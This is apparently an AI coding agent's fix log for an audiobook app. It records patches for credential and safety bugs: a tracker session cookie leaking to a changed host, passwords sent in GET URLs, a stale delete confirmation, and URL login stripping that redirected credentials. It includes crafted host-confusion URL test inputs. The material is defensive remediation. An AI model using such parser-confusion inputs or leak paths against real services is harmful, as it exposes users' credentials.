New module `tests/test_watcher_uncertain_handoff.py` (9 cases), plus one changed assertion. In `tests/test_watcher.py`, `test_restart_holds_unknown_tracker_download_for_review` previously expected 0 credits counted after a crash during a credit download. It now expects 1, which is the intended conservative behaviour.

Before the fix (source files stashed, new tests run against `46c9c64` code):

```
ERROR: test_explicit_retry_resolves_the_hold
ERROR: test_redownload_resolves_the_hold
ERROR: test_add_with_an_unconfirmable_client_is_held
ERROR: test_rows_parked_by_an_uncertain_handoff_before_the_column_are_held
FAIL: test_a_request_that_never_left_spends_nothing_and_may_be_auto_retried
FAIL: test_an_error_answer_to_a_credit_request_is_held_too
FAIL: test_timeout_after_a_credit_request_is_counted_and_never_auto_retried
FAIL: test_crash_during_a_credit_download_is_counted_and_held
Ran 9 tests in 0.157s
FAILED (failures=4, errors=4)
```

`test_a_failed_download_that_asked_for_no_credit_is_still_auto_retried` is a guard against over-holding, so it passes both before and after. After the fix, all 9 pass. The related modules (`test_watcher`, `test_watcher_auto_retry`, `test_watcher_budget`, `test_adopt_snatched`, `test_d1_data_safety` and the new one) gave `Ran 154 tests in 7.626s` / `OK`.

### Gate (commit `ee2701b`)

#### `python3 -m unittest discover -s tests -q`

Exit 0. Actual tail:

```
----------------------------------------------------------------------
Ran 4591 tests in 1008.067s

OK
```

#### `python3 docs/verify-page.py`

Port 8099 was held by another worktree on the first attempt (`OSError: [Errno 98] Address already in use`, before any check ran). The rerun used `VERIFY_PORT=8197`, set in-process through `runpy`. Actual final output:

```
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `ruff check .`

Ruff 0.17.4 (`ruff`) was run through a small counting script (--base=46c9c64). The first run on the commit showed +2 E501, caused by two SQL string lines in `state.py`. Those lines were split and folded into the same commit. Final `--statistics`, identical for HEAD and for base `46c9c64`:

```
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1144 errors.
```

No findings were added and there are 0 invalid-syntax findings. Matching, tiering and unit selection were untouched, so the match bench is not required.

### Needs decision

1. **Conservative counting of tracker error answers.** Any credit download that got a sent request and then failed is counted as one spent credit. That includes an HTTP 4xx/5xx answer from the tracker, not only a timeout. Counting this way can use up the daily wedge budget early when the tracker is unhealthy. The owner may know that the tracker never charges on an error status, and could then narrow the rule to "no answer / non-torrent 200". I did not guess at this.
2. **Definite add failures.** Suppose the download client refuses the add and confirms the torrent is **not** present. The credit is certainly spent, and the note still says "Review the download client before retrying", but the row stays eligible for auto-retry. That case is not ambiguous, so I left it alone. The owner should decide whether it should also be held for an explicit Retry.
3. **Legacy rows.** The migration only sets the hold on existing rows. It does not add ledger entries for their possible spends, because their spend time is unknown and they are most likely already outside the 24 h window.
4. **No UI badge.** The hold is visible only through the row note. `handoff_review` is not exposed in `_wishlist_row` or the API.

---

# FIXES — pass/wq-2026-12-20-core-3

## 2026-12-20-core-3 — HIGH — Stop can be ignored before encoding or during publication preparation

- **Status** Fixed. The required gate passed.
- **Target** `/opt/data/wt-wq-2026-12-20-core-3`, branch `pass/wq-2026-12-20-core-3`, base `1eea97e`.
- **Commit** `2026-12-20-core-3: honour Stop through conversion and publication preparation`. The gate ran on code commit `8d8c38c`. The final commit includes this report.
- **What changed** `Control.begin_unit()` preserves the Stop event already set during an audit or a wait for the encoder. The pipeline raises `Stopped` before chapter planning, before each format, and under the publication lock after verification. The encoder checks Stop at entry and again after output verification. The journaled publication checks Stop after staging and sealing, immediately before changing the destinations. The existing recovery path removes staging and preserves the previous output. The interrupted row and scratch cleanup use the existing `Stopped` handling. Resume clears the Stop event, and a swap already in progress finishes through the publication journal. `docs/using.md` documents these controls.

### Regression tests

The five targeted cases in the existing test modules exercise the control event, Stop during output probing, audit-to-encode cancellation, cancellation after the final format verifies, and cancellation during staging of a replacement. The pipeline cases check the interrupted status, no pending publication, scratch cleanup, no newly published audio, and preservation of prior files and recorded output when replacing.

`python3 -m unittest tests.test_control.TestControl.test_begin_unit_preserves_a_stop_during_audit tests.test_encode_correctness.DurationCheckTests.test_stop_during_output_verification tests.test_d1_data_safety.StopConversionTests -v`

Before the code fix, the five cases failed as follows (excerpts from `regression-before.log`).

```
AssertionError: False is not true
AssertionError: Stopped not raised
AssertionError: 'converted' != 'interrupted'
AssertionError: Lists differ: ['m4b', 'mp3'] != []
AssertionError: 'converted' != 'interrupted'
----------------------------------------------------------------------
Ran 5 tests in 0.226s

FAILED (failures=5)
```

After the fix (`regression-after.log`):

```
test_begin_unit_preserves_a_stop_during_audit (tests.test_control.TestControl.test_begin_unit_preserves_a_stop_during_audit) ... ok
test_stop_during_output_verification (tests.test_encode_correctness.DurationCheckTests.test_stop_during_output_verification) ... ok
test_stop_after_last_encode_prevents_publication (tests.test_d1_data_safety.StopConversionTests.test_stop_after_last_encode_prevents_publication) ... ok
test_stop_during_audit_prevents_encoding (tests.test_d1_data_safety.StopConversionTests.test_stop_during_audit_prevents_encoding) ... ok
test_stop_during_staging_keeps_the_previous_book (tests.test_d1_data_safety.StopConversionTests.test_stop_during_staging_keeps_the_previous_book) ... ok

----------------------------------------------------------------------
Ran 5 tests in 0.155s

OK
```

### Gate

Logs are in `/tmp/audiobind-core-3-gate/`. Python 3.14.9, FFmpeg/FFprobe 7.0.2-static, Node.js 24.19.0 and Ruff 0.17.8 were used. The gate's PATH points to a disposable bin directory with symlinks to the existing standalone tools from an earlier pass; no project dependencies were added.

#### `python3 -m unittest discover -s tests -q`

Exit 0. Actual output from `full-suite.log`:

```
----------------------------------------------------------------------
Ran 4582 tests in 1020.757s

OK
```

#### `python3 docs/verify-page.py`

Exit 0. Served the throwaway state on port 42203. The log recorded 249 `ok` checks. Actual final output:

```
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `ruff check .`

Exit 1 for the existing lint findings. The Ruff JSON diagnostics were compared with the base commit by file, rule and message, including source text for E501 lines. No findings were added or removed. Actual `ruff check . --statistics` output:

```
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	UP032	[*] str-format
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1144 errors.
[*] 59 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparison output:

```
Baseline diagnostics: 1144
Current diagnostics: 1144
Added diagnostics: 0
Removed diagnostics: 0
Baseline E501: 1049
Current E501: 1049
Current invalid-syntax: 0
```

This meets the repository lint gate. Matching, tiering and unit selection were unaffected, so the match bench was outside the required gate for this finding.

### Needs decision

None.

---

# FIXES — pass/wq-2026-12-20-core-2

## 2026-12-20-core-2 — HIGH — Changing tracker presets can expose the existing session cookie

- **Status** Fixed. The gate passed on the code commit (output below).
- **Target** `/opt/data/wt-wq-2026-12-20-core-2`, branch `pass/wq-2026-12-20-core-2`, base `caa4de5`.
- **Commit** `6aea02c 2026-12-20-core-2: bind the tracker session to the tracker origin it was given for`.
  The gate ran on that commit. The next commit adds only this report.
- **Code vs brief**
  - These cited lines resolve at the base: `preset.py` 55-69 (`FILLABLE`, with `"TRACKER_URL": "tracker_url"`),
    `watcher.py` 185-186 (`make_tracker` passes `tracker_session`), and `tracker.py` 1182 (the `Cookie` header).
  - `web.py` 15096-15100 does not resolve: at the base those lines are in the wishlist handler. The preset
    write is in `_handle_watcher_preset`, at line 15311 at the base:
    `set_meta_many({f"setting_{key}": preset.values[key] ...})`.
  - The same hole existed in two other places that write `tracker_url` without touching the session: the
    Settings Save (`_handle_settings`) and `reset_keys`.

### What changed

- `audiobind/config.py`
  - `tracker_origin(url)`: `scheme://host:port`, lower-cased, with the default port filled in. It is `""`
    when the URL has no readable http(s) host.
  - A new meta row, `tracker_session_binding = {"origin", "fp"}`. `fp` is the sha256 of the session; the
    session itself is never stored there. `set_effective` publishes the row in the same snapshot map as the
    overrides, under a slot that is not a setting key.
  - `_bound_session` is applied in `setting_effective`, `effective_val` and `effective_values`. If the session
    matches the bound fingerprint and the tracker URL's origin differs from the bound origin, the session is
    returned as `""`. Everything that sends it reads these getters: `make_tracker`, the route snapshot, the
    MAM IP updater and the wizard test. With the session empty, the client refuses (`the tracker session is
    not set`) and the Watcher field reads *not set*, so a fresh session has to be pasted.
  - `session_binding_write(written)` returns the binding row to store in the **same** transaction as a
    settings write:
    - A session in the write (typed or reset) is bound to the URL saved with it.
    - A session left alone keeps its binding.
    - A session that was never bound (saved before this fix, or the container's) is bound to the origin it
      has been sent to. A session set before any address is bound to the first one.
    - No session and no binding: nothing is written.
- `audiobind/web.py`: preset apply, Settings Save and `reset_keys` each merge `session_binding_write(...)`
  into their single `set_meta_many`.
- `docs/acquisition.md`: the `TRACKER_SESSION` row says the session is tied to the URL's origin.
- Tests:
  - New file `tests/test_session_origin_binding.py`, 12 tests:
    - A preset to another host withholds the session (Cookie header, getter and route).
    - A fresh paste for the new host is sent.
    - A same-origin preset (`HTTPS://Tracker.example:443/`) keeps the session.
    - A session saved before this fix is withheld.
    - The container session is withheld.
    - A Save to another host, port or scheme withholds it.
    - Moving back to the original origin sends it again.
    - Resetting to the container URL withholds it.
    - A session pasted before any URL is bound to the first URL.
    - `tracker_origin` cases.
    - The binding row never holds the session.
  - Changes to existing tests:
    - `test_watcher_gui_settings.py::test_tracker_refusal_and_unreachable_fail_closed` saved a new host
      (`http://127.0.0.1:9`) and expected the container session to be sent there. That is the leak this
      finding closes. The test now pastes a session for that host and still checks that an unreachable
      tracker fails closed without echoing either session.
    - `test_a_multi_setting_save_is_one_write_and_never_calls_set_meta`: the binding is part of the one
      write. The test now asserts the binding's origin, then checks the settings keys as before.
    - `test_definitions.py` (`written()` helper, plus a binding assertion) and
      `test_wizard_preset.py::test_applying_writes_exactly_the_fillable_settings_and_none_of_the_personal_ones`:
      the binding row is not a setting. It is left out of the "exactly the fillable settings" comparison, and
      its origin is asserted. No personal setting is written, as before.

### Fails before, passes after

The new test file was run against a `git archive` of the base `caa4de5`:

```
FAIL: test_the_old_session_is_not_sent_to_the_new_host (...TestAPresetThatMovesTheTracker...)
... 7 failures, 4 errors in total
Ran 12 tests in 6.275s
FAILED (failures=7, errors=4)
```

The one test that also passes on the base is `test_a_fresh_session_pasted_for_the_new_host_is_sent`. A fresh
session was already sent before the fix. On `6aea02c`: `Ran 12 tests ... OK`.

### Gate (commit `6aea02c`)

**1. Unit suite.** Run on a `git archive` copy of `6aea02c` with
`python3 -X faulthandler -m unittest discover -s tests -t . -v` (log: `/tmp/core2-gate/gate-6aea02c.log`):

```
Ran 4577 tests in 1004.188s
OK
```

**2. Earlier gate runs, recorded rather than retried blindly:**

- **First full run, uncommitted tree, `-q`: `exit -11` (SIGSEGV), no `Ran` line.** The log ends with
  `test_audit_p6_apikeys` lines. This is the same spot as the intermittent crash recorded on 2026-12-20 in the
  ux-1 pass, just before `test_audit_p7_discover`'s threaded worker tests.
- **Diagnostic rerun with faulthandler on the first commit (`5166dfc`): no crash.** Result:
  `Ran 4577 tests`, `FAILED (failures=5)`. All five were caused by this change: three preset tests and two
  watcher-GUI tests that asserted the exact write set or expected the old session to reach a new host. They
  were fixed as described above, and the fix was folded into the single commit `6aea02c`. The final run is
  green.

**3. `docs/verify-page.py`.** Port 8099 was held by another process (`OSError: [Errno 98]`). It was run in
process with `VERIFY_PORT=8214`:

```
FAILURES: none
```

**4. `ruff check .`.** Run through `briefs/tools/ruff_stats_s5.py --base=caa4de5`, ruff 0.17.4. The worktree and
the base are identical: 1144 findings, of which E501 1049, I001 26, F401 21, B905 16, F541 4, and
**0 invalid-syntax**. There are no new findings.

### Needs decision (owner)

- **Container URL changed between restarts.** A session that was never bound is still sent to the new URL
  when the owner changes the container's `TRACKER_URL` between restarts and nothing is saved in the app. This
  applies to a session saved before this fix, or the container's own `TRACKER_SESSION`. Binding at startup
  would not help, because it would bind to the new URL. Closing it means treating every unbound session as
  withheld after upgrade, which makes every existing install paste its cookie once. Left as is.
- **Session verdict after a preset.** Applying a preset still does not clear the stored "session OK / rejected"
  verdict, as before this fix. A Save does clear it. That is outside this finding. Once the session is
  withheld, the watcher reports `TRACKER_SESSION` as not set and does not run.
- **Intermittent SIGSEGV.** This is the second time it has hit near `test_audit_p7_discover`, on two different
  branches. The run that crashed had no faulthandler, so there is no traceback yet.

## 2026-12-19-web-3 — HIGH — Delete confirmation can authorize removal of a subsequently replaced book

- **Status** Fixed. The required gate passed on the code commit (see below).
- **Target** `/opt/data/wt-wq-2026-12-19-web-3`, branch `pass/wq-2026-12-19-web-3`, base `9bef773`.
- **Commit** `3d16f15 2026-12-19-web-3: bind delete confirmation to the preflight revision and file
  inventory`. The gate ran on that commit. The next commit adds only this report.
- **Code vs brief** The cited lines resolve at the base, a few lines off. 12218-12223 is
  `_delete_source_confirmation` (the warning text, built by the preflight). 2027-2028 is
  `abModalConfirm`. 14201-14209 is the start of the `delete` branch of `_handle_unit_action`. The
  evidence line `JSON.stringify({action:'delete', path: path, confirm: true, ...extra})` was at 2045.
  It sent nothing that tied the confirm to the warning the operator had read. The executor re-read
  the row under its locks and deleted whatever that row and its folders held *then*.

### What changed

- `audiobind/web.py`, new `delete_revision(unit)`. It is a sha256 over three things:
  - the whole row, every column. This covers `output` and the recorded source ownership in `detail`.
    Only `detail.reopen` is left out: the page clears it when it shows the book, and it does not
    change what a delete removes.
  - the source inventory a delete would take, through `pipeline.source_entries` (each entry's
    size/mtime_ns, or kind/inode for links). It covers the recorded targets, or the unit's folder
    for a legacy row with nothing recorded.
  - the output folder's files, each with `file_identity` [size, mtime_ns], or just the output file
    when it sits directly in the output root.

  An unreadable or absent part becomes a marker string that is hashed with everything else, so it
  never raises.
- `delete_preflight` returns `"revision"`. It is computed *before* the warning text reads the disk,
  so a change made while the warning is being built also invalidates the confirm.
- In the delete executor, the revision is recomputed inside the `unit_writer` and `publication_lock`
  hold, right after the post-recovery re-read of the row. If the confirm carries a `revision` that no
  longer matches, the response is 409 `{"revision_changed": true, "source_partial": false, "error": …}`.
  That happens before any output claim, legacy-file question, staging or removal, so nothing is
  touched. An empty string counts as a mismatch.
- Page script:
  - `abOpenDeleteModal` stores the preflight's revision on the confirm button and arms
    DELETE PERMANENTLY only when the answer carries one.
  - `abModalConfirm` sends the revision with both requests (the first, and the F15 legacy-files
    follow-up).
  - On `revision_changed` it leaves the window open and fetches the current warning. It shows
    "This book changed after this window opened … nothing was deleted. Check what Delete will
    remove now, then confirm again." ahead of the new warning, and the button stays disabled until
    that warning arrives.
- `docs/using.md` (Deleting a book) describes the renewed confirmation.

### Regression tests

New file `tests/test_delete_revision.py`. It runs against a real server, with a node harness for the
page script.

- `test_a_book_reconverted_in_another_tab_is_not_deleted_on_the_old_confirmation` is the finding's
  own scenario. After the preflight, the row is re-pointed to a new output in another folder. The
  old revision gets a 409, and both outputs, the source and the row survive. A fresh preflight
  returns a different revision, and that confirm deletes the book.
- `test_a_source_file_that_arrived_after_the_warning_needs_a_new_confirmation` uses a legacy row
  (the executor takes "what the folder holds now"). `02.mp3` is added after the warning, and the
  delete is refused with the file intact.
- `test_an_output_file_replaced_after_the_warning_needs_a_new_confirmation`: the output is rewritten
  in place, and the delete is refused.
- `test_an_unchanged_book_is_deleted_on_its_confirmation` and `test_an_empty_revision_is_not_a_confirmation`.
- `test_seeing_the_recheck_notice_does_not_move_the_revision`.
- `DialogSendsAndRenewsTheRevision` (node): the confirm sends `revision: "r1"`. On `revision_changed`
  the window stays open and re-fetches `/api/delete-preflight`, disarmed and not busy. The new answer
  re-arms it with `"CHANGED. NEW WARNING"` and revision `r2`, which the next confirm sends. An answer
  without a revision does not arm the button.

`tests/test_audit_p7_preflight.py`: the existing harness's fake preflight answers now carry
`revision: 'r'`. Without it the button stays disarmed by design. The assertions are unchanged.

Before the fix (the new test file run against base `9bef773`'s `web.py` in a throwaway copy):
`Ran 7 tests` / `FAILED (failures=2, errors=5)`. The errors are `KeyError: 'revision'` (the base
preflight has none). The live failure is `test_an_empty_revision_is_not_a_confirmation`: base
answered 200 and deleted the book. After the fix: `Ran 7 tests` / `OK`.

The first full-suite run (on the uncommitted change) was **red**: `Ran 4565 tests` /
`FAILED (failures=19)`. Every failure was `TypeError: Cannot read properties of undefined (reading
'revision')` in eight older node harnesses (`test_claim_race_toast`, `test_delete_modal_inflight`,
`test_fix_b9_delete_toast`, `test_fix_c2_delete_truth`, `test_legacy_output_prompt`,
`test_non_json_refusal`). Their stub confirm button has no `dataset`. The read became
`(btn.dataset && btn.dataset.revision) || ''`, and those modules plus the new tests then gave
`Ran 62 tests` / `OK`. The fix was committed and the gate below ran on that commit.

### Gate (run on `3d16f15`)

#### `python3 -m unittest discover -s tests -q`  (exit 0, 990 s)

```
watcher test (session) failed: RuntimeError
watcher test (tracker) failed: RuntimeError
watcher test (qbit) failed: ValueError
watcher test (ip) failed: OSError
watcher test (session) failed: TrackerAuthError
.../tempfile.py:538: ResourceWarning: Implicitly cleaning up <HTTPError 404: 'Not Found'>
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4565 tests in 989.611s

OK
```

The lines above the rule are expected log output from tests. They are not failures.

#### `python3 docs/verify-page.py`

The first run exited 1 with `OSError: [Errno 98] Address already in use`. Port 8099 was held
elsewhere, and no check ran. It was rerun unchanged on a free port, with `VERIFY_PORT` set
in-process through `runpy`: 249 `ok` checks. The last lines were:

```
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `ruff check .`

`ruff` 0.17.4 is not on PATH. It was run through `briefs/tools/ruff_stats_s5.py --base=9bef773`, on
the work tree and on a `git archive` copy of the base. There were zero `invalid-syntax` findings.
The per-rule counts are identical (1049 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, …), with
`Found 1144 errors.` on both sides. The first draft added 4 E501, and all four were wrapped before
the commit.

`tests.matchbench` was not run. The change does not touch matching, tiering or unit selection.

### Needs decision

- **A delete with no `revision` still runs as before.** The page always sends one now. A
  script calling `POST /api/unit` `{"action":"delete","confirm":true}` without a revision (for
  example with an API key) still deletes the book as it is at that moment. That is the old
  contract, and it was kept so existing automation does not break. If you want every delete bound
  to a reviewed preflight, make `revision` mandatory: a missing one would get the same 409. About 55
  test posts and `docs/verify-page.py`'s ingest delete would then need to fetch
  `/api/delete-preflight` first.
- **The revision is strict.** Any change to the row, even one that leaves the files alone (for
  example a scan updating `source_missed` or `updated_at`), asks the operator to confirm again. That
  is the safe direction. If it proves noisy, the row part could be narrowed to `output`,
  `output_root`, `source` and the ownership in `detail`.

# Previous pass — pass/wq-2026-12-19-web-2

## 2026-12-19-web-2 — HIGH — Account forms can expose passwords in URLs

- **Status** Fixed. The required gate passed on the code commit (see below).
- **Target** `/opt/data/wt-wq-2026-12-19-web-2`, branch `pass/wq-2026-12-19-web-2`.
- **Commit** `cb697c2 2026-12-19-web-2: credential forms say method="post"`. The gate ran on that
  commit. The next commit adds only this report.
- **Code vs brief** The cited lines have moved a few lines down at HEAD, but they point at the same
  forms. Lines 3660-3680 and 3692-3705 are `ACCOUNT_HTML` (change password, change username). Line
  3704 on is `ACCOUNT_LEGACY_HTML` (create account). The 3727-3736 range is the start of
  `API_KEYS_HTML`, whose new-credential form also carries a named `current` password field. That
  makes four forms. None named a method, so without the script they submitted as GET.

### What changed

- `audiobind/web.py`: the four forms now carry `method="post"` with an explicit `action`. The
  three account forms post to `/api/account`, and the new-credential form posts to
  `/api/credentials`. These are the endpoints that `abAccountSubmit` / `abKeyCreate` already call.
  When the script runs, nothing changes: the handler builds a JSON body, `fetch`es it and cancels
  the native submit. When it does not run, the browser sends a urlencoded POST body to that path.
  No password goes into the URL, history or proxy log. `_post_refusal` answers that request 415
  ("requests must be sent as application/json") before it routes, so nothing is changed. CSP
  `form-action 'self'` allows both actions.
- Nothing else was touched. Every other `<form>` in `web.py` was checked:
  - login, setup and sign-out already say `method="post"`.
  - search and discover are deliberate GETs with no secrets.
  - The secret inputs in Settings (`_watch_secret_control`) and the wizard (`ab-wiz-pass`,
    `ab-wiz-tsession`) have **no `name`**, so a native submit never serialises them. See "Needs
    decision".

### Regression tests

`tests/test_account_web.py`, new class `CredentialFormsPost`. It parses the HTML with
`html.parser` and finds every `<form>` that contains a named `type="password"` input:

- `test_account_and_credential_forms_post`: with an account, there are exactly 3 such forms in
  the section render and 3 in the full Settings page. Each one has `method="post"` and an action
  starting with `/`.
- `test_legacy_create_account_form_posts`: on an AUTH_TOKEN install, the create-account form does
  the same.
- `test_a_scriptless_form_post_changes_nothing`: a same-origin urlencoded POST (what a scriptless
  submit sends) to `/api/account` and `/api/credentials` gets a 415. The password hash is unchanged
  and no API key is created. This pins the server behaviour that makes the new `action` safe. It
  passed before the fix as well.

Before the fix (new test, old `web.py`): `Ran 3 tests` / `FAILED (failures=2)`. The failure was
`AssertionError: '' != 'post'` for `data-acct="password"` and for `data-acct="create"`.
After: `python3 -m unittest tests.test_account_web tests.test_settings_tabs tests.test_settings_tiles`
→ `Ran 112 tests in 49.291s` / `OK`.

### Gate (run on `cb697c2`)

#### `python3 -m unittest discover -s tests -q`  (exit 0, 857 s)

```
watcher test (qbit) failed: ValueError
watcher test (ip) failed: OSError
watcher test (session) failed: TrackerAuthError
.../tempfile.py:538: ResourceWarning: Implicitly cleaning up <HTTPError 404: 'Not Found'>
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4558 tests in 856.914s

OK
```

The lines above the rule are expected log output from tests. They are not failures.

#### `python3 docs/verify-page.py`

The first run exited 1 with `OSError: [Errno 98] Address already in use`. Port 8099 was held
elsewhere, and no check ran. It was rerun unchanged with `VERIFY_PORT=8219`, set in-process
through `runpy`: 249 `ok` checks, including "settings: API credentials panel (... new-credential
form with label, scope and password ...)". The last lines were:

```
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `ruff check .`

`ruff` 0.17.4 was run through `briefs/tools/ruff_stats_s5.py --base=HEAD`, on the work tree and on
a `git archive` copy of the base `3d0880b`. There were zero `invalid-syntax` findings. The per-rule
counts are identical: 1049 E501, 26 I001, 21 F401, 16 B905, 15 UP031, 4 F541, ...,
`Found 1144 errors.` on both sides. The first draft of the test added 2 E501, and both lines were
wrapped before the commit.

`tests.matchbench` was not run. The change does not touch matching, tiering or unit selection.

### Needs decision

- **Settings and wizard forms still name no method.** `#ab-settings-form` and the three wizard
  forms rely on `data-prevent-submit` (JS). Their secret inputs (qBittorrent password, tracker
  session) have no `name`, so a scriptless GET cannot carry them today, and they were left alone
  to keep this fix to the finding. If you want defence in depth, so that a future `name=` on a
  secret input cannot reintroduce the leak, add `method="post"` to those forms as well. Without the
  script, those forms would then POST to the page path and get a 404 JSON instead of reloading the
  page.
- A scriptless submit of an account form now shows a raw JSON 415 page. Nothing leaks and nothing
  changes. A friendlier no-script page would mean accepting urlencoded bodies on `/api/account`,
  which `_post_refusal` refuses on purpose (cross-site request guard), so it was not done.

# Previous pass — pass/wq-2026-12-17-support-3

## 2026-12-17-support-3 — HIGH — URL credential stripping can redirect credentials to an unintended host

- **Status** Fixed. The required gate passed (verify-page on a free port, see below).
- **Target** `/opt/data/wt-wq-2026-12-17-support-3`, branch `pass/wq-2026-12-17-support-3`.
- **Commit** `2026-12-17-support-3: take a saved URL's login only from its authority`. The gate ran on
  code commit `67fd298`. The final commit adds this report and is otherwise the same code.
- **Code vs brief** The brief cites `config.py` lines 308-309. At HEAD those lines are `_qbit_url`,
  the Settings validator. It already uses `urlsplit` and was not the bug. The defect was
  `util.strip_url_login` (`text.rfind("@")`). Its only caller is `config._without_login`, which runs
  on every saved `*_url` setting in `set_effective`.

### What changed

- `audiobind/util.py` `strip_url_login`: the login is now looked for only in the authority. That is
  the text after `scheme://` (or from the start when there is no scheme) up to the first `/`, `?`
  or `#`, the same split urllib uses to choose the host the clients connect to. Within the
  authority the login still ends at the last `@`, so a password containing `@` is still removed
  whole. An `@` in the path, query or fragment is not touched. If the value has an `@` and what
  remains of the authority is not a well-formed `host[:port]`, the function raises `ValueError`.
  A well-formed `host[:port]` is an RFC 3986 reg-name or a bracketed IPv6 literal, with an optional
  numeric port no higher than 65535 and no `\` anywhere in the authority. A `\` is rejected because
  a browser-style parser ends the host there and urllib does not.
- `audiobind/config.py` `_without_login`: when the cleaned value equals the saved one, nothing is
  logged. Before, `http://nas/qbit@other.example` was logged as "held a login". A `ValueError`
  makes the effective value `""`, so the client reports itself unusable (`watcher._Unusable`) and
  no request is sent. This is logged once per value, without the value: "has an @ but no clear
  host[:port]; it is not used - save the field again".

Before → after:

| saved value | before | after |
|---|---|---|
| `http://nas/qbit@other.example` | `http://other.example` | unchanged, no warning |
| `http://nas:8080/x?y=a@b` | `http://b` | unchanged, no warning |
| `http://u@nas:8080/q@other` | `http://other` | `http://nas:8080/q@other` |
| `http://u@s@host:8080/rpc` | `http://host:8080/rpc` | same |
| `http://u:p/w@host:8080` | `http://host:8080` | `""` (not used), warning |

### Regression tests

`tests/test_saved_urls.py`:
- New: `test_an_at_outside_the_authority_is_not_a_login`,
  `test_a_login_before_a_path_with_at_keeps_the_real_host`, `test_an_unclear_host_is_not_used`,
  and `StripUrlLoginTests` (two unit tests on `strip_url_login`).
- `test_a_password_with_slash_or_at_is_removed_whole` is renamed to
  `test_a_password_with_at_is_removed_whole`. Its `/`-in-password case moved to
  `test_an_unclear_host_is_not_used`, because strictly that value has the authority `user:p`.

Fail-before check: the new test file ran against a `git archive HEAD~1` copy of the code
(`/tmp/ab_s3_before.py`). Actual output:

```
FAIL: test_login_is_taken_only_from_the_authority (tests.test_saved_urls.StripUrlLoginTests.test_login_is_taken_only_from_the_authority)
FAIL: test_malformed_authority_is_rejected (tests.test_saved_urls.StripUrlLoginTests.test_malformed_authority_is_rejected)
FAIL: test_a_login_before_a_path_with_at_keeps_the_real_host (tests.test_saved_urls.StrippedOnReadTests.test_a_login_before_a_path_with_at_keeps_the_real_host)
FAIL: test_an_at_outside_the_authority_is_not_a_login (...) (raw='http://nas/qbit@other.example')
FAIL: test_an_at_outside_the_authority_is_not_a_login (...) (raw='http://nas:8080/x?to=a@other.example')
FAIL: test_an_at_outside_the_authority_is_not_a_login (...) (raw='https://nas/rpc#me@other.example')
FAIL: test_an_unclear_host_is_not_used (...) (raw='http://legacyuser:p/s3cret-legacy-pw@host:8080')
FAIL: test_an_unclear_host_is_not_used (...) (raw='http://legacyuser@')
FAIL: test_an_unclear_host_is_not_used (...) (raw='http://legacyuser@h:99999')
FAIL: test_an_unclear_host_is_not_used (...) (raw='http://legacyuser@a b')
FAIL: test_an_unclear_host_is_not_used (...) (raw='http://legacyuser@h\\@other.example')
Ran 19 tests in 7.293s
FAILED (failures=11)
```

After: `python3 -m unittest tests.test_saved_urls tests.test_env_urls` → `Ran 29 tests in 7.833s` / `OK`.

### Gate (run on `67fd298`)

#### `python3 -m unittest discover -s tests -q`  (exit 0, 888 s)

```
watcher test (session) failed: TrackerAuthError
.../tempfile.py:538: ResourceWarning: Implicitly cleaning up <HTTPError 404: 'Not Found'>
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4492 tests in 886.241s

OK
```

The three lines above the rule are expected log output from tests. They are not failures.

#### `python3 docs/verify-page.py`

The first run exited 1 with `OSError: [Errno 98] Address already in use`. Port 8099 was held by
another worktree, and no check ran. It was rerun unchanged on a free port, with `VERIFY_PORT` set
in-process through `runpy` (`/tmp/ab_s3_verify.py`): 249 `ok` checks. The last lines were:

```
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `ruff check .`

Zero `invalid-syntax` findings. The per-rule counts are identical to the base commit `2fc9c35`,
which was run on a `git archive` copy:

```
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
   1	F841 	[ ] unused-variable
Found 1145 errors.            (base 2fc9c35: Found 1145 errors, same per-rule counts)
```

`tests.matchbench` was not run. The change does not touch matching, tiering or unit selection.

### Needs decision

- **A saved legacy URL with an unencoded `/` in its password is no longer used.** An example is
  `http://user:p/w@host`. Before, it was read as host `host`. Now it is `""` until the field is
